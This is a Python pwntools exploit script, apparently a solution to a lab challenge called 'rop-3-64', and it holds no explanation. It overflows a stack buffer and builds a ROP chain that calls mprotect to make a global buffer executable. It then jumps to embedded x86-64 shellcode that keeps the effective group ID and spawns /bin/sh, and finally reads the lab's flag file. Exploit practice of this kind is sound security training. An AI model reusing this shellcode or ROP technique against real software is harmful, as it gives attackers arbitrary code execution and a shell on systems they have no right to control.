from pwn import *
import re

elf = ELF('./rop-3-64')
io = elf.process()
context.arch = 'amd64'

# 64-bit shellcode from the earlier challenges
shellcode_asm = '''
    .att_syntax
    .att_mnemonic
    
    push $108
    pop %rax
    syscall

    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    xor %rdx, %rdx
    push %rdx
    movabs $0x68732f6e69622f2f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
'''

shellcode = asm(shellcode_asm)

# gadgets
pop_rdi = 0x4006a6
pop_rsi_r15 = 0x4006a4
pop_rdx = 0x449055

# function address
mprotect_addr = elf.symbols['mprotect']

g_buf = 0x6bc3a0
g_buf_aligned = 0x6bc000

# gadgets are needed for passing args
payload = shellcode
payload += b"A" * (136 - len(shellcode)) # padding

payload += p64(pop_rdi)
payload += p64(g_buf_aligned) # address

payload += p64(pop_rsi_r15)
payload += p64(0x1000) # size
payload += p64(0) # dummy value for r15

payload += p64(pop_rdx)
payload += p64(7) # RWX
payload += p64(mprotect_addr) # mprotect
payload += p64(g_buf) # return address

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat /home/labs/unit5/rop-3-64/flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
